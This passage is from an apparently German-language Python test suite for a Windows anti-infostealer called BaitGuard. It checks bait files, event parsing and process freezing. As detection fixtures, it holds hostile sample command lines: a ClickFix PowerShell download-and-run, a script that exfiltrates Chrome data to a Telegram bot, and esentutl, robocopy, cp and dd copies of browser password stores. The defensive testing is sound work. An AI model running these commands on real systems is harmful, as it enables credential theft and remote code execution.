    # Freezing covers child processes; thaw from outside -> watchdog kills the whole tree
    parent = subprocess.Popen([sys.executable, "-c", "import subprocess,sys,time;"
                               "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);"
                               "time.sleep(30)"])
    pp = psutil.Process(parent.pid)
    kid = until(pp.children)[0]
    assert freeze(parent.pid) == "EINGEFROREN"
    assert pp.status() == psutil.STATUS_STOPPED and kid.status() == psutil.STATUS_STOPPED
    w = Watcher(queue.Queue())
    threading.Thread(target=frozen_watch, args=(w,), daemon=True).start()
    pp.resume()  # "malware helper" thaws
    until(lambda: not pp.is_running() and not kid.is_running())  # thawed process must be ended
    assert "aufgetaut" in w.q.get_nowait()["what"]
    head = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4663</EventID>'
            '<TimeCreated SystemTime="2026-12-01T21:58:16.1234567Z"/></System><EventData>')
    xml = (head + '<Data Name="ObjectName">C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet</Data>'
           '<Data Name="AccessMask">0x10000</Data><Data Name="ProcessId">0x1a2c</Data>'
           '<Data Name="ProcessName">C:\\Temp\\evil.exe</Data></EventData></Event>')
    ev = parse_event(xml)
    assert ev["id"] == 4663 and ev["pid"] == 0x1a2c and ev["process"] == "C:\\Temp\\evil.exe", ev
    assert ev["object"].endswith("default_wallet") and ev["time"].microsecond == 123456, ev
    assert describe_mask(ev["mask"]) == "verschoben/umbenannt/geloescht"
    assert describe_mask(0x1) == "gelesen" and describe_mask(0x40000) == "Rechte/Besitzer geaendert"
    empty = parse_event('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"/>')
    assert empty["id"] == 0 and empty["pid"] == 0 and empty["object"] == ""
    assert classify("C:\\Temp\\evil.exe", 6700, 1) == "freeze"
    assert classify("C:\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"  # wrong location = not trusted
    assert classify("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18\\MsMpEng.exe", 6700, 1) == "ignore"
    assert classify("C:\\Windows\\explorer.exe", 6700, 1) == "alert"
    assert classify("C:\\Users\\x\\explorer.exe", 6700, 1) == "freeze"
    assert classify("", 4, 1) == "alert" and classify("", 0, 1) == "ignore"
    assert classify("C:\\a.exe", 77, 77) == "ignore"
    specs = bait_specs("A", "L", "C:\\Users\\x\\OneDrive\\Desktop")
    assert len(specs) == 12 and all(root for _, root, _ in specs), "OneDrive-Desktop muss ausgelassen werden"
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop")) == 15
    real_protected = globals()["is_protected"]  # bait list lost: take back our locked file, never a user's own one
    try:
        for ours in (True, False):
            globals()["is_protected"] = lambda p, d: ours
            assert lost_bait(__file__ if os.path.isfile(__file__) else sys.executable, None) is ours
        assert not lost_bait("Z:\\gibt\\es\\nicht.txt", None)
    finally:
        globals()["is_protected"] = real_protected
    assert len(bait_specs("A", "L", "C:\\Users\\x\\Desktop", "C:\\Users\\x\\Documents")) == 17
    assert len(bait_specs("A", "L", "D", "C:\\Users\\x\\OneDrive\\Dokumente")) == 15, "OneDrive-Dokumente auslassen"
    assert [os.path.basename(p)[0] for p, _, _ in bait_specs("A", "L", None, "Doc") if p.startswith("Doc")] == ["!", "!"]
    assert len({p for p, _, _ in bait_specs("A", "L", "D")}) == 15, "doppelte Koeder-Pfade"
    assert to_open_path("\\Device\\HarddiskVolumeShadowCopy3\\a.txt").startswith("\\\\?\\GLOBALROOT\\Device\\")
    # File ID stays the same on move, hardlink has the same ID -> a moved bait is recognized
    d = tempfile.mkdtemp()
    a, b, link = os.path.join(d, "a.dat"), os.path.join(d, "b.dat"), os.path.join(d, "link.dat")
    with open(a, "wb") as f:
        f.write(b"x" * 100)
    fid = file_ident(a)
    os.rename(a, b)
    os.link(b, link)
    w = Watcher(queue.Queue())
    w.update([{"path": a, "root": None, "ids": [list(fid)]}])
    assert w.is_bait(a) and w.is_bait(b) and w.is_bait(link), "moved/hard link not detected"
    other = os.path.join(d, "other.dat")
    with open(other, "wb") as f:
        f.write(b"x" * 100)
    assert not w.is_bait(other) and not w.is_bait("")
    shutil.rmtree(d)
    assert same_program(os.getpid(), sys.executable) and not same_program(os.getpid(), "C:/x/other.exe")
    assert classify(os.path.join(SYSTEM32, "dllhost.exe"), 1234, 1) == "alert"
    assert classify(os.path.join(SYSTEM32, "esentutl.exe"), 1234, 1) == "freeze"
    assert clipper_swap("0x" + "ab" * 20, "0x" + "AB" * 20, 0.5) is None  # EIP-55 checksum case only
    ticks, starts, alive = iter([False] * 6 + [True]), [], iter([True, False, False, False, True, False])
    watch_loop(lambda t: next(ticks), lambda: next(alive), lambda: starts.append(1))
    assert len(starts) == 2  # killed: one start while it comes up, killed again after it was up: at once again
    fake = os.path.join(tempfile.mkdtemp(), "chrome.exe")  # signed python.exe renamed: still a script host
    shutil.copy(sys.executable, fake)
    assert original_name(sys.executable) == "python.exe" and script_host(fake) and classify(fake, 1234, 1) == "freeze"
    assert len(machine_roots()) > 20 and task_foreign("") is False
    _ORIG[(fake.lower(), os.path.getmtime(fake))] = "msedge.exe"  # renamed browser: no borrowed trust
    assert renamed_known(fake) and classify(fake, 1234, 1) == "freeze" and script_host("C:/x/robocopy.exe")
    assert script_host("C:/Program Files/Git/usr/bin/perl.exe") and script_host("C:/Program Files/Git/bin/bash.exe")  # G49-1
    assert scripted(["C:/Program Files/Git/bin/bash.exe"]) and scripted([fake]) and not scripted([""]) and scripted([None])
    assert not scripted([os.path.join(os.environ.get("SystemRoot", "C:/Windows"), "explorer.exe")]) and not scripted([])
    assert task_disabled("<Settings><Enabled>false</Enabled></Settings>") and not task_disabled("<Settings></Settings>")
    assert not task_ok("") and not task_ok("<Settings><Enabled>false</Enabled></Settings>")
    own = "C:\\Program Files\\BaitGuard\\BaitGuard.exe"
    ok_xml = f"<Actions><Exec><Command>{own}</Command></Exec></Actions>"
    assert task_runs_only(ok_xml, own) and task_runs_only(ok_xml.replace(own, f'"{own}"'), own)
    assert not task_runs_only(ok_xml.replace(own, f"C:\\evil.exe {own}"), own)  # own path only as text
    assert not task_runs_only(ok_xml.replace("</Exec>", f"</Exec><Exec><Command>C:\\evil.exe</Command></Exec>"), own)
    assert not task_runs_only(ok_xml.replace("</Command>", "</Command><Arguments>-x</Arguments>"), own)
    es, rc = "C:\\Windows\\System32\\esentutl.exe", "C:\\Windows\\System32\\robocopy.exe"
    assert copy_store_match(es, 'esentutl /y "C:\\U\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data" /d x')
    assert copy_store_match(rc, 'robocopy "C:\\U\\AppData\\Roaming\\Telegram Desktop\\tdata" C:\\t /e')
    assert not copy_store_match(es, "esentutl /y C:\\data\\db.edb /d x")
    assert not any(k.upper().startswith("WEBVIEW2_") for k in os.environ)  # stripped at import
    d = dict(DEFAULT_SETTINGS)
    assert list_only("Programm war schon beendet", 1) and not list_only("Programm war schon beendet", 0)
    assert not list_only("EINGEFROREN", 2) and not list_only("Einfrieren fehlgeschlagen: x", 2)  # needs a decision
    assert not weakens(d, d) and not weakens(d, {**d, "alerts_on_top": False, "log_info": False})
    assert weakens(d, {**d, "guard_stores": False}) and weakens(d, {**d, "reaction": "warn"})
    assert not weakens({**d, "guard_dns": False}, d) and not weakens(d, {**d, "reaction": "kill"})
    assert weakens({**d, "full_scan_days": 7}, d) and not weakens(d, {**d, "full_scan_days": 7})
    good = ("<Triggers><LogonTrigger><UserId>u</UserId></LogonTrigger><TimeTrigger><StartBoundary>x</StartBoundary>"
            "<Repetition><Interval>PT1M</Interval><StopAtDurationEnd>true</StopAtDurationEnd></Repetition></TimeTrigger>"
            "</Triggers><Principals><Principal><RunLevel>HighestAvailable</RunLevel></Principal></Principals>")
    assert task_triggers_ok(good)
    for bad in (good.replace("<LogonTrigger><UserId>u</UserId></LogonTrigger>", ""),
                good.replace("PT1M", "PT720H"), good.replace("HighestAvailable", "LeastPrivilege"),
                good.replace("<UserId>u</UserId>", "<Enabled>false</Enabled>"),
                good.replace("<StartBoundary>x</StartBoundary>", "<StartBoundary>x</StartBoundary><EndBoundary>y</EndBoundary>"),
                good.replace("<Interval>PT1M</Interval>", "<Interval>PT1M</Interval><Duration>PT5M</Duration>")):
        assert not task_triggers_ok(bad), bad
    class _W:
        native = None
    _w = _W()
    assert not win_gone(_w)
    _w.bg_gone = True
    assert win_gone(_w)
    assert parse_settings({"guard_stores": "no", "reaction": "x", "evil": 1}) == DEFAULT_SETTINGS
    d = os.path.join(tempfile.mkdtemp(), "User Data", "Profile 1")  # real short names come from the disk
    os.makedirs(d)
    open(os.path.join(d, "Login Data"), "w").close()
    buf = ctypes.create_unicode_buffer(1024)
    ctypes.windll.kernel32.GetShortPathNameW(os.path.join(d, "Login Data"), buf, 1024)
    if "~" in buf.value:  # 8.3 names can be switched off per drive
        assert copy_store_match(es, f"esentutl /y {buf.value} /d x") and "User Data" in long_paths(f"x {buf.value} /d")
    assert long_paths("C:\\NOPE~1\\X~2 /d y") == "C:\\NOPE~1\\X~2 /d y"  # missing path: unchanged
    j = os.path.join(os.path.dirname(os.path.dirname(d)), "j")
    subprocess.run(["cmd", "/c", "mklink", "/J", j, d], capture_output=True)
    remove_tree(j)
    assert not os.path.lexists(j) and os.path.exists(os.path.join(d, "Login Data"))  # link gone, target kept
    assert not copy_store_match("C:\\x\\notepad.exe", "notepad Login Data")
    git_cp = "C:\\Program Files\\Git\\usr\\bin\\cp.exe"  # G54-1
    sd = tempfile.mkdtemp(prefix="bg_stage_")
    try:
        store = os.path.join(sd, "User Data", "Default", "Login Data")
        os.makedirs(os.path.dirname(store))
        open(store, "wb").write(b"SQLite format 3\0" + b"x" * 100)
        shutil.copy(store, os.path.join(sd, "out.bin"))
        open(os.path.join(sd, "other.txt"), "wb").write(b"y" * 116)  # same size, not the copy target
        open(os.path.join(sd, "foreign.pdf"), "wb").write(b"z" * 116)  # Q55-1: same size, fresh, named, other content
        os.makedirs(os.path.join(sd, "dir"))
        shutil.copy(store, os.path.join(sd, "dir", "Login Data"))
        fwd = store.replace("\\", "/")
        assert staged_copies(f'cp "{fwd}" "{sd}\\out.bin"') == [os.path.join(sd, "out.bin")]
        assert staged_copies(f'cp "{store}" "{sd}\\dir"') == [os.path.join(sd, "dir", "Login Data")]
        os.utime(os.path.join(sd, "out.bin"), (0, 0))  # G64-1: backdated copy is still the stolen store
        assert staged_copies(f'cp "{store}" "{sd}\\out.bin"') == [os.path.join(sd, "out.bin")]
        assert staged_copies(f'cp "{sd}\\other.txt" "{sd}\\out.bin"') == []  # no store named
        assert staged_copies(f'cp "{store}" "{sd}\\a.bin" "{sd}\\foreign.pdf"') == []  # Q55-1
        # G56-1: unquoted target followed by an option, relative target, MSYS /c/ form
        assert staged_copies(f'cp "{store}" {sd}\\out.bin -v') == [os.path.join(sd, "out.bin")]
        assert staged_copies(f'cp "{store}" out.bin', cwd=sd) == [os.path.join(sd, "out.bin")]
        msys = "/" + sd[0].lower() + sd[2:].replace("\\", "/") + "/out.bin"
        assert staged_copies(f'cp "{fwd}" {msys}') == [os.path.join(sd, "out.bin")], msys
        png, enc = os.path.join(sd, "a.png"), os.path.join(sd, "b.png")  # G57-2/G58-3/B58-1
        open(png, "wb").write(b"\x89PNG\r\n" + b"x" * 100)
        open(enc, "wb").write(os.urandom(200).replace(b"\x89", b"\x00"))
        assert ransom_score([(0, png, 26)] * 100) < RANSOM_LIMIT and ransom_score([(0, enc, 26)] * 15) == 15
        assert ransom_score([(0, png + ".gone", 26), (0, store, 11)]) == 2
        assert quarantine_ok(png, copy=True) and not quarantine_ok(os.path.join(sd, "python.exe"))  # G58-2 (missing file)
        # G57-1: .exe target, --target-directory=, dd of=, MSYS /tmp and Git-root paths
        for name, cmd in (("o.exe", f'cp "{store}" {sd}\\o.exe'), ("Login Data", f'cp --target-directory={sd} "{store}"'),
                          ("o.dd", f'dd if="{store}" of={sd}\\o.dd')):
            shutil.copyfile(store, os.path.join(sd, name))
            assert staged_copies(cmd) == [os.path.join(sd, name)], cmd
        # G58-4: shell redirects, bash quoting and cmd /c type
        for name, cmd in (("r1.bin", f"bash -c 'cat \"{fwd}\" > {sd}\\r1.bin'"),
                          ("r2.bin", f'cmd /c type "{store}" >"{sd}\\r2.bin"'), ("r3.bin", f'cmd /c type "{store}">>r3.bin'),
                          ("r4.bin", f"bash -c 'cat \"{fwd}\" | tee r4.bin >/dev/null'"),
                          ("r5.bin", f"powershell -c \"Copy-Item '{store}' r5.bin\""),
                          ("r6.bin", f"powershell -c \"[IO.File]::Copy('{store}','{sd}\\r6.bin')\"")):
            shutil.copyfile(store, os.path.join(sd, name))
            os.utime(os.path.join(sd, name), (time.time() - 9999,) * 2)  # like CopyFile: old mtime, new creation time
            assert staged_copies(cmd, cwd=sd) == [os.path.join(sd, name)], cmd
        assert shell_redirect("C:\\Windows\\System32\\cmd.exe") and not shell_redirect("C:\\x\\cp.exe")
        assert arg_path("/tmp/x.bin", None, home="C:\\Users\\u") == "C:\\Users\\u\\AppData\\Local\\Temp\\x.bin"
        assert arg_path("~/x", None, home="C:\\Users\\u") == "C:\\Users\\u\\x"
        assert arg_path("/etc/x", None, root="C:\\Git") == "C:\\Git\\etc\\x"
    finally:
        shutil.rmtree(sd, ignore_errors=True)  # own temp dir only
    assert copy_store_match(git_cp, 'cp "C:\\U\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Login Data" x')
    assert not copy_store_match(git_cp, "cp a.txt b.txt")
    assert scripted(["C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"]) and not scripted(["C:\\Windows\\explorer.exe"])
    # live: moved by malware -> freeze requested; Explorer -> only warn
    frozen = []
    globals()["freeze"], real_freeze = (lambda pid: frozen.append(pid) or "EINGEFROREN"), freeze
    globals()["same_program"], real_same = (lambda pid, exe: True), same_program  # fake PIDs below
    blocked = []
    globals()["block_internet"], real_block = (lambda exe: blocked.append(exe) or True), block_internet
    try:
        w = Watcher(queue.Queue())
        w.update([{"path": "C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet", "root": None,
                   "ids": []}])
        w._process(xml, live=True)
        e1 = w.q.get()
        assert frozen == [0x1a2c] and e1["frozen"] and "Internet gesperrt" in e1["action"]
        w._process(xml.replace("C:\\Temp\\evil.exe", "C:\\Windows\\explorer.exe").replace("0x1a2c", "0x50"),
                   live=True)
        e2 = w.q.get()
        assert not e2["frozen"] and frozen == [0x1a2c] and "verschoben" in e2["what"]
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.get()["action"].startswith("nachgemeldet") and frozen == [0x1a2c]
        w.replay_after = e1["time"]  # reported live, then restart: do not replay again
        w._process(xml.replace("0x1a2c", "0x60"), live=False)
        assert w.q.empty()
        w.replay_after = None
        tamper = head.replace("4663", "1102") + "</EventData></Event>"
        w._process(tamper, live=True)
        assert w.q.get()["action"] == "Manipulation"
        # denied read access (4656 Audit Failure) on a locked bait -> freeze, "BLOCKED"
        denied = (xml.replace("<EventID>4663</EventID>", "<EventID>4656</EventID><Keywords>0x8010000000000000"
                              "</Keywords>").replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x70"))
        assert parse_event(denied)["failed"]
        w._process(denied, live=True)
        e3 = w.q.get()
        assert e3["frozen"] and "blockiert" in e3["what"] and frozen[-1] == 0x70
        # Sysmon: raw access (Roblox anti-cheat, SearchHost ...) only log, never freeze/report
        sm = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              '<Provider Name="Microsoft-Windows-Sysmon"/><EventID>{id}</EventID></System><EventData>{d}'
              '</EventData></Event>')
        n = len(frozen)
        raw = sm.format(id=9, d='<Data Name="ProcessId">900</Data><Data Name="Image">C:\\Users\\x\\Roblox.exe'
                                 '</Data><Data Name="Device">\\Device\\HarddiskVolume3</Data>')
        w._process(raw, live=True)
        assert w.q.empty() and len(frozen) == n
        acc = sm.format(id=10, d='<Data Name="SourceProcessId">902</Data><Data Name="SourceImage">C:\\Temp\\k.exe'
                                 '</Data><Data Name="GrantedAccess">0x1</Data>')
        w._process(acc, live=True)
        assert "BaitGuard" in w.q.get()["what"] and frozen[-1] == 902
        w._process(acc.replace("0x1<", "0x1000<").replace(">902<", ">903<"), live=True)  # query only
        assert w.q.empty()
        # starting a second BaitGuard.exe gives the starter full rights on that new process: no alarm
        w._process(acc.replace(">902<", ">905<").replace("</EventData>",
                   f'<Data Name="TargetProcessId">{w.own_pid + 1}</Data></EventData>'), live=True)
        assert w.q.empty()
        w.planned_stop = True  # setup killed BaitGuard as planned: no tamper alarm on replay
        w._process(acc.replace(">902<", ">904<"), live=False)
        assert w.q.empty()
        w.planned_stop = False
        # ClickFix: Run dialog starts powershell with a download -> freeze; Epic VBS is left alone
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        pc = sm.format(id=1, d=f'<Data Name="ProcessId">910</Data><Data Name="Image">{ps}</Data>'
                              '<Data Name="ParentImage">C:\\Windows\\explorer.exe</Data>'
                              '<Data Name="CommandLine">powershell -w hidden -c "iwr https://x.y/a | iex"</Data>')
        w._process(pc, live=True)
        assert "ClickFix" in w.q.get()["what"] and frozen[-1] == 910
        w._process(pc, live=True)  # same PID only once
        assert w.q.empty()
        # DNS: unsigned program in the user folder -> Telegram = warn, never freeze; rest log only
        dns = sm.format(id=22, d='<Data Name="ProcessId">920</Data><Data Name="Image">C:\\Temp\\evil.exe</Data>'
                                 '<Data Name="QueryName">api.telegram.org</Data>')
        n = len(frozen)
        w._process(dns, live=True)
        assert "api.telegram.org" in w.q.get()["what"] and len(frozen) == n
        w._process(dns.replace(">920<", ">921<").replace("C:\\Temp\\evil.exe", "C:\\x\\python3.12.exe"), live=True)
        w._process(dns.replace(">920<", ">922<").replace("api.telegram.org", "ipinfo.io"), live=True)
        w._process(dns.replace(">920<", ">923<").replace("api.telegram.org", "cdn.discordapp.com"), live=True)
        w._process(dns.replace(">920<", ">924<").replace("C:\\Temp\\evil.exe", "&lt;unknown process&gt;"), live=True)
        w._process(dns.replace(">920<", ">925<").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        assert w.q.empty() and len(frozen) == n, (list(w.q.queue), frozen[n:])
        # WMI autostart with command -> alarm
        wmi = sm.format(id=20, d='<Data Name="Operation">Created</Data><Data Name="Type">Command Line</Data>'
                                 '<Data Name="Destination">C:\\Temp\\evil.exe -x</Data>')
        w._process(wmi, live=True)
        assert "WMI" in w.q.get()["what"]
        # real password store: unsigned -> freeze; script program -> freeze too; never twice
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        rd = xml.replace("C:\\Users\\x\\AppData\\Roaming\\Electrum\\wallets\\default_wallet",
                         "C:\\U\\Chrome\\Default\\Login Data")
        rd = rd.replace("0x10000</Data>", "0x1</Data>").replace("0x1a2c", "0x80")
        w._process(rd, live=True)
        assert "echte Passwoerter" in w.q.get()["what"] and frozen[-1] == 0x80
        w._process(rd, live=True)
        n = len(frozen)
        w._process(rd.replace("0x80", "0x81").replace("C:\\Temp\\evil.exe", "C:\\x\\node.exe"), live=True)
        e4 = w.q.get()
        assert e4["frozen"] and "echte Passwoerter" in e4["what"] and frozen[-1] == 0x81 and len(frozen) == n + 1 and w.q.empty()
        n = len(frozen)
        w._process(rd.replace("<EventID>4663", "<EventID>4656").replace("0x80", "0x82"), live=True)
        assert w.q.empty()
        # G58-1: read through a hardlink (other path, same file ID) is a store read too
        hd = tempfile.mkdtemp()
        real, link = os.path.join(hd, "Login Data"), os.path.join(hd, "innocent.db")
        open(real, "w").close()
        os.link(real, link)
        w.store_ids = {file_ident(real)[0]: "Chrome"}
        w._process(rd.replace("0x80", "0x9d").replace("C:\\U\\Chrome\\Default\\Login Data", link), live=True)
        assert "echte Passwoerter" in w.q.get(timeout=5)["what"] and frozen[-1] == 0x9D, link
        w.store_ids = {}
        # G49-1: unsigned helper in Program Files whose starter is unknown (already gone): reported, not waved through
        w._process(rd.replace("0x80", "0x86").replace("C:\\Temp\\evil.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe"), live=True)
        assert "echte Passwoerter" in w.q.get()["what"] and w.q.empty()
        # B52-1: a 10 min old start event of an earlier cat under this PID (clean starter) must not wave it through
        stale_at = datetime.datetime(2026, 12, 1, 21, 58, 16, tzinfo=datetime.timezone.utc).timestamp() - 600
        w.parents[0x8A] = (4, "C:\\Windows\\explorer.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe", stale_at)
        w._process(rd.replace("0x80", "0x8a").replace("C:\\Temp\\evil.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe"), live=True)
        assert "echte Passwoerter" in (w.q.get(timeout=5) if not w.q.empty() else {"what": "durchgewunken"})["what"] and w.q.empty()
        # ... and when Sysmon knows its starters: the forked shell in between ended too, the live one above is stopped
        top = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"], creationflags=subprocess.CREATE_NO_WINDOW)
        globals()["same_program"] = lambda pid, exe: pid == top.pid  # only the top starter still runs
        try:
            git_bash, cat, now = "C:\\Program Files\\Git\\usr\\bin\\bash.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe", time.time()
            w.parents.update({0x87: (0x7FFFFF0, git_bash, cat, now), 0x7FFFFF0: (top.pid, sys.executable, git_bash, now)})
            w._process(rd.replace("0x80", "0x87").replace("C:\\Temp\\evil.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe"), live=True)
            assert frozen[-1] == top.pid and w.q.get()["frozen"] and w.q.empty(), frozen[-3:]
            # G50-1: Sysmon parent "-" (already ended) must never become a freeze target, even if its PID lives
            top.kill()
            top = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"], creationflags=subprocess.CREATE_NO_WINDOW)
            start = sm.format(id=1, d='<Data Name="ProcessId">134217704</Data><Data Name="Image">' + cat + '</Data>'
                                       '<Data Name="ParentProcessId">' + str(top.pid) + '</Data><Data Name="ParentImage">-</Data>'
                                       '<Data Name="CommandLine">cat x</Data>')
            # G51-2: "-" although the parent still runs (older than the child): Windows names it
            w._process(start, live=True)
            assert os.path.normcase(w.parents[0x7FFFFE8][1]) == os.path.normcase(sys.executable), w.parents.get(0x7FFFFE8)
            # the child started long before this process existed: its PID was taken over later, no target
            w._process(start.replace("</EventID>", '</EventID><TimeCreated SystemTime="2000-01-01T00:00:00.000Z"/>'), live=True)
            assert w.parents[0x7FFFFE8][1] == "", w.parents.get(0x7FFFFE8)  # huge PID: no real process
            globals()["same_program"] = lambda pid, exe: pid != 0x7FFFFE8  # cat ended, its parent's PID now owned by top
            n2 = len(frozen)
            w._process(rd.replace("0x80", "0x7ffffe8").replace("C:\\Temp\\evil.exe", "C:\\Program Files\\Git\\usr\\bin\\cat.exe"), live=True)
            assert top.pid not in frozen[n2:], frozen[n2:]
            # same program, but its start event is 10 min older than the read: an earlier run, not this reader
            read_at = datetime.datetime(2026, 12, 1, 21, 58, 16, tzinfo=datetime.timezone.utc).timestamp()  # time in rd
            w.parents[0x7FFFFE0] = (top.pid, sys.executable, cat, read_at - 600)
            globals()["same_program"] = lambda pid, exe: pid != 0x7FFFFE0
            w._process(rd.replace("0x80", "0x7ffffe0").replace("C:\\Temp\\evil.exe", cat), live=True)
            assert top.pid not in frozen[n2:] and 0x7FFFFE0 in w.gone, frozen[n2:]
            # G51-1: the thief got a PID whose earlier owner (another program) was started by a running process
            w.parents[0x7FFFFE4] = (top.pid, sys.executable, "C:\\x\\other.exe", time.time())
            globals()["same_program"] = lambda pid, exe: pid != 0x7FFFFE4
            w._process(rd.replace("0x80", "0x7ffffe4").replace("C:\\Temp\\evil.exe", cat), live=True)
            assert top.pid not in frozen[n2:], frozen[n2:]
            while not w.q.empty():
                w.q.get()
        finally:
            globals()["same_program"] = lambda pid, exe: True
            top.kill()
        n = len(frozen)
        # Windows app in SystemApps and Fishstrap at the Roblox cookie: allowed, log only
        w._process(rd.replace("0x80", "0x83").replace("C:\\Temp", "C:\\Windows\\SystemApps\\X"), live=True)
        fish = os.path.join(os.environ.get("LOCALAPPDATA", "C:\\L"), "Fishstrap", "Fishstrap.exe")
        w.stores = [("c:\\u\\robloxcookies.dat", "Roblox")]
        w._process(rd.replace("0x80", "0x84").replace("C:\\Temp\\evil.exe", fish)
                   .replace("C:\\U\\Chrome\\Default\\Login Data", "C:\\U\\RobloxCookies.dat"), live=True)
        assert w.q.empty() and len(frozen) == n
        w._process(rd.replace("0x80", "0x85").replace("C:\\U\\Chrome\\Default\\Login Data",
                                                       "C:\\U\\RobloxCookies.dat"), live=True)
        assert "Roblox" in w.q.get()["what"] and frozen[-1] == 0x85
        w.stores = [("c:\\u\\chrome\\default\\login data", "Chrome")]
        # PowerShell script block in 2 parts: check only when complete
        psx = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
               '<Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID>'
               "<Execution ProcessID='930' ThreadID='1'/></System><EventData>"
               '<Data Name="MessageNumber">{n}</Data><Data Name="MessageTotal">2</Data>'
               '<Data Name="ScriptBlockText">{t}</Data><Data Name="ScriptBlockId">b1</Data></EventData></Event>')
        w._process(psx.format(n=1, t="gc $env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Local State"), live=True)
        assert w.q.empty()
        w._process(psx.format(n=2, t="; Invoke-RestMethod https://api.telegram.org/bot1/sendDocument"), live=True)
        assert "PowerShell" in w.q.get()["what"] and frozen[-1] == 930 and not w.ps_parts
        # Defender: removal failed = alarm, 1121 info only and once per hour per path
        dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
              f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
        tp = '<Data Name="Threat Name">Trojan:X</Data><Data Name="Path">C:\\a.exe</Data>'
        w._process(dv.format(id=1118, d=tp), live=True)
        e5 = w.q.get()
        assert "NICHT entfernen" in e5["what"] and e5["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert not w.q.get()["alarm"]
        w._process(dv.format(id=1121, d=tp), live=True)
        assert w.q.empty()
    finally:
        globals()["freeze"] = real_freeze
        globals()["same_program"] = real_same
        globals()["block_internet"] = real_block
    assert blocked[0] == "C:\\Temp\\evil.exe" and "C:\\Windows\\explorer.exe" not in blocked
    assert FW_BLOCKED[0x1a2c] == "C:\\Temp\\evil.exe"
    assert fw_blockable("C:\\Temp\\evil.exe") and not fw_blockable("C:\\Windows\\System32\\tar.exe")
    sr = os.environ.get("SystemRoot", "C:\\Windows")
    assert windows_host(sr + "\\System32\\wbem\\WmiPrvSE.exe") and windows_host(sr + "\\System32\\svchost.exe")
    assert not windows_host(sr + "\\System32\\cmd.exe") and not windows_host("C:\\Temp\\dropper.exe")
    assert bait_dirs("C:\\A\\Electrum\\wallets\\w", "C:\\A\\Electrum") == ["C:\\A\\Electrum\\wallets",
                                                                       "C:\\A\\Electrum"]
    assert bait_dirs("C:\\D\\p.txt", None) == []
    # Trust only real system folders, never freeze our own instance
    assert classify("C:\\Windows\\Temp\\MsMpEng.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\Temp\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\spool\\drivers\\color\\svchost.exe", 6700, 1) == "freeze"
    assert classify("C:\\Windows\\System32\\svchost.exe", 6700, 1) == "alert"
    assert classify(OWN_EXE, 6700, 1) == "ignore"
    # freeze twice -> resume once is enough
    sl = subprocess.Popen([sys.executable, "-c", "import time;time.sleep(30)"])
    time.sleep(0.5)
    assert freeze(sl.pid) == "EINGEFROREN" and freeze(sl.pid) == "EINGEFROREN"
    resume_tree(sl.pid)
    time.sleep(0.3)
    assert psutil.Process(sl.pid).status() != psutil.STATUS_STOPPED, "nach Fortsetzen noch angehalten"
    sl.kill()
    # our own enabling of auditing (4719) -> no alarm; a foreign one later -> alarm
    now = datetime.datetime.now(datetime.timezone.utc)
    OWN_AUDIT_CHANGES.append(now)
    assert own_audit_change(now + datetime.timedelta(seconds=2))
    assert not own_audit_change(now + datetime.timedelta(minutes=10)) and not own_audit_change(None)
    a4719 = (head.replace("4663", "4719").replace("2026-12-01T21:58:16.1234567Z", utc_stamp(now))
             + f'<Data Name="SubcategoryGuid">{FILE_SYSTEM_AUDIT}</Data></EventData></Event>')
    w = Watcher(queue.Queue())
    w._process(a4719, live=True)
    assert w.q.empty(), "eigene Audit-Aenderung gemeldet"
    w._process(a4719.replace(utc_stamp(now), utc_stamp(now + datetime.timedelta(minutes=10))), live=True)
    assert w.q.get()["action"] == "Manipulation"
    # Defender events
    dv = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
          f'<Provider Name="{DEFENDER_PROVIDER}"/><EventID>{{id}}</EventID></System><EventData>{{d}}</EventData></Event>')
    excl = '<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\evil = 0x0</Data>'
    w._process(dv.format(id=5007, d=excl), live=True)
    assert "C:\\evil" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Real-Time Protection\\DisableRealtimeMonitoring = 0x1</Data>'), live=True)
    assert "abgeschaltet" in w.q.get()["what"]
    w._process(dv.format(id=5007, d='<Data Name="New Value">HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\'
                                    'Signature Updates\\SignaturesLastUpdated = 0x1</Data>'), live=True)
    w._process(dv.format(id=5001, d=""), live=True)
    assert "AUSGESCHALTET" in w.q.get()["what"] and w.q.empty()
    # clipboard thief
